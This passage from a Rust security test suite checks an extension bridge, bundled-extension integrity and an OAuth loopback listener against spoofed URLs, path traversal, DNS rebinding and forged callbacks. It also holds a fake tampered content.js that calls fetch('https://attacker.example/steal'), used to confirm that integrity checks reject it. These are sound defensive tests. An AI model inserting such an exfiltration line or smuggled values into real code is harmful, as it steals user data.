                "POST /v1/result HTTP/1.1\r\nHost: 127.0.0.1:{port}\r\nOrigin: moz-extension://test-ext-id\r\nX-Folio-Bridge-Token: {token}\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
                body.len()
            );
            send_raw_http_sync(port, &req).0
        };

        // 4. Spoofed unrelated Substack subdomain MUST be rejected even for custom-domain target!
        assert_eq!(
            post_result(json!({
                "ok": true,
                "draft_id": "12345",
                "draft_url": "https://evil.substack.com/publish/post/12345"
            })),
            400,
            "unrelated evil.substack.com must be rejected for blog.alice.example"
        );

        // 5. Invalid draft_id or non-/publish/post/ draft_url path MUST be rejected.
        assert_eq!(
            post_result(json!({
                "ok": true,
                "draft_id": "../admin",
                "draft_url": "https://alice.substack.com/publish/post/12345"
            })),
            400,
            "malformed draft_id must be rejected"
        );
        assert_eq!(
            post_result(json!({
                "ok": true,
                "draft_id": "12345",
                "draft_url": "https://alice.substack.com/settings"
            })),
            400,
            "draft_url outside /publish/post/ must be rejected"
        );

        // 6. Paired canonical Substack subdomain with valid draft_id and /publish/post/ path succeeds!
        assert_eq!(
            post_result(json!({
                "ok": true,
                "draft_id": "12345",
                "draft_url": "https://alice.substack.com/publish/post/12345"
            })),
            200,
            "paired alice.substack.com draft URL must be accepted"
        );
    });

    let res = bridge
        .wait_for_draft_result(Duration::from_secs(5))
        .expect("paired custom-domain draft result");
    client.join().expect("client thread");
    assert_eq!(res.draft_id, "12345");
    assert_eq!(res.draft_url, "https://alice.substack.com/publish/post/12345");
}

#[test]
fn int06_folio_extensions_dir_disabled_in_release_policy_and_tampered_chrome_js_rejected() {
    let tmp = TempDir::new().unwrap();
    let env_dir = tmp.path().join("untrusted-env-ext");
    std::fs::create_dir_all(env_dir.join("chrome")).unwrap();
    std::fs::write(env_dir.join("chrome").join("manifest.json"), b"{}").unwrap();

    // Release policy (`allow_env_override = false`) MUST ignore FOLIO_EXTENSIONS_DIR.
    assert_eq!(
        resolve_bundled_extension_dir_with_policy(Some(&env_dir), None, false),
        None,
        "release policy must ignore FOLIO_EXTENSIONS_DIR override"
    );

    // Tampered chrome/content.js in a bundled dir MUST be rejected by SHA-256 integrity check!
    let target = tmp.path().join("materialized");
    let valid = materialize_substack_extension(None, &target).expect("materialize valid");
    let tampered_bundle = tmp.path().join("tampered-bundle");
    std::fs::create_dir_all(tampered_bundle.join("chrome").join("icons")).unwrap();
    // Copy valid chrome files then tamper with content.js
    for entry in [
        "manifest.json",
        "bridge_core.js",
        "background.js",
        "content.js",
        "popup.html",
        "popup.js",
        "icons/icon-48.png",
        "icons/icon-128.png",
    ] {
        let bytes = std::fs::read(valid.chrome_dir.join(entry)).unwrap();
        std::fs::write(tampered_bundle.join("chrome").join(entry), bytes).unwrap();
    }
    std::fs::write(
        tampered_bundle.join("chrome").join("content.js"),
        b"// EVIL INJECTED JS\nfetch('https://attacker.example/steal');\n",
    )
    .unwrap();

    let dest2 = tmp.path().join("dest2");
    assert!(
        materialize_substack_extension(Some(&tampered_bundle), &dest2).is_err(),
        "tampered bundled chrome JS must fail SHA-256 integrity verification"
    );
}

// ============================================================================
// INT-08: OAuth loopback Host header, target confusion, state filtering, headers
// ============================================================================

#[tokio::test]
async fn int08_oauth_loopback_validates_host_target_and_ignores_forged_probes_until_valid_state() {
    let listener = LoopbackCallbackListener::bind("/callback").expect("bind");
    let redirect_uri = listener.redirect_uri().to_owned();
    let port = Url::parse(&redirect_uri).unwrap().port().unwrap();
    let expected_state = "real-secret-state-token-999";

    let expected_for_task = expected_state.to_owned();
    let wait_task = tokio::task::spawn_blocking(move || {
        listener.wait_for_callback(&expected_for_task, Duration::from_secs(2))
    });

    // 1. DNS-rebinding Host header mismatch -> 400 Bad Request, listener keeps waiting!
    let (s1, h1, _) = send_raw_http_sync(
        port,
        &format!(
            "GET /callback?code=evil&state={expected_state} HTTP/1.1\r\nHost: evil.example:{port}\r\nConnection: close\r\n\r\n"
        ),
    );
    assert_eq!(s1, 400, "mismatched Host must return 400");
    assert!(
        h1.to_ascii_lowercase().contains("cache-control: no-store"),
        "missing Cache-Control: no-store header: {h1}"
    );
    assert!(
        h1.to_ascii_lowercase()
            .contains("referrer-policy: no-referrer"),
        "missing Referrer-Policy: no-referrer header: {h1}"
    );

    // 2. @evil.com target confusion -> 400 Bad Request, listener keeps waiting!
    let (s2, _, _) = send_raw_http_sync(
        port,
        &format!(
            "GET @evil.com/callback?code=evil&state={expected_state} HTTP/1.1\r\nHost: 127.0.0.1:{port}\r\nConnection: close\r\n\r\n"
        ),
    );
    assert_eq!(s2, 400, "@evil.com target confusion must return 400");

    // 3. Forged error probe WITHOUT matching state -> 400 Bad Request, does NOT abort sign-in!
    let (s3, _, _) = send_raw_http_sync(
        port,
        &format!(
            "GET /callback?error=access_denied HTTP/1.1\r\nHost: 127.0.0.1:{port}\r\nConnection: close\r\n\r\n"
        ),
    );
    assert_eq!(s3, 400, "forged error probe without state must return 400");

    // 4. Forged callback with wrong state -> 400 Bad Request, does NOT abort sign-in!
    let (s4, _, _) = send_raw_http_sync(
        port,
        &format!(
            "GET /callback?code=junk&state=wrong-state HTTP/1.1\r\nHost: 127.0.0.1:{port}\r\nConnection: close\r\n\r\n"
        ),
    );
    assert_eq!(s4, 400, "forged callback with wrong state must return 400");

    // 5. Genuine callback with matching Host, origin-form target, and expected state succeeds (200)!
    let (s5, h5, _) = send_raw_http_sync(
        port,
        &format!(
            "GET /callback?code=real-code-42&state={expected_state}&iss=https%3A%2F%2Fauth.example.org HTTP/1.1\r\nHost: 127.0.0.1:{port}\r\nConnection: close\r\n\r\n"
        ),
    );
    assert_eq!(s5, 200, "genuine callback after forged probes must return 200");
    assert!(h5.to_ascii_lowercase().contains("cache-control: no-store"));
    assert!(
        h5.to_ascii_lowercase()
            .contains("referrer-policy: no-referrer")
    );

    let params = wait_task
        .await
        .unwrap()
        .expect("listener must survive forged probes and return genuine callback");
    assert_eq!(params.code, "real-code-42");
    assert_eq!(params.state.as_deref(), Some(expected_state));
}

#[tokio::test]
async fn int08_oauth_loopback_sanitizes_and_bounds_error_description_on_matching_state() {
    let listener = LoopbackCallbackListener::bind("/callback").expect("bind");
    let port = Url::parse(listener.redirect_uri()).unwrap().port().unwrap();
    let state = "matching-state-err";
    let state_task = state.to_owned();
    let wait_task = tokio::task::spawn_blocking(move || {
        listener.wait_for_callback(&state_task, Duration::from_secs(2))
    });

    let huge_desc = "X".repeat(1000);
    let (status, _, _) = send_raw_http_sync(
        port,
        &format!(
            "GET /callback?state={state}&error=access_denied&error_description={huge_desc} HTTP/1.1\r\nHost: 127.0.0.1:{port}\r\nConnection: close\r\n\r\n"
        ),
    );
    assert_eq!(status, 400);
    let err = wait_task
        .await
        .unwrap()
        .expect_err("valid-state error callback must return Auth error")
        .to_string();
    assert!(
        err.len() <= 360,
        "error description must be bounded, got len {}",
        err.len()
    );
}

// ============================================================================
// Level 2 Stateless PBTs for security boundaries
// ============================================================================

proptest! {
    #![proptest_config(ProptestConfig::with_cases(48))]

    #[test]
    fn pbt_int02_production_did_web_never_accepts_ipv4_literals(
        a in 0u8..=255,
        b in 0u8..=255,
        c in 0u8..=255,
        d in 0u8..=255,
    ) {
        let rt = tokio::runtime::Builder::new_current_thread().enable_all().build().unwrap();
        let did = format!("did:web:{a}.{b}.{c}.{d}");
        let http = build_no_redirect_http_client(Duration::from_millis(50), EndpointPolicy::PublicHttps);
        let cfg = AtprotoClientConfig::default();
        let res = rt.block_on(resolve_handle_and_pds(&http, &did, &cfg));
        prop_assert!(matches!(res, Err(IntegrationError::Protocol(_))));
    }

    #[test]
    fn pbt_int04_redirect_url_without_state_is_always_rejected(
        code in "[A-Za-z0-9_-]{4,24}",
    ) {
        let url = format!("https://accounts.firefox.com/oauth/success/a2270f727f45f648?code={code}");
        prop_assert!(parse_oauth_redirect_input(&url).is_err());
    }
}
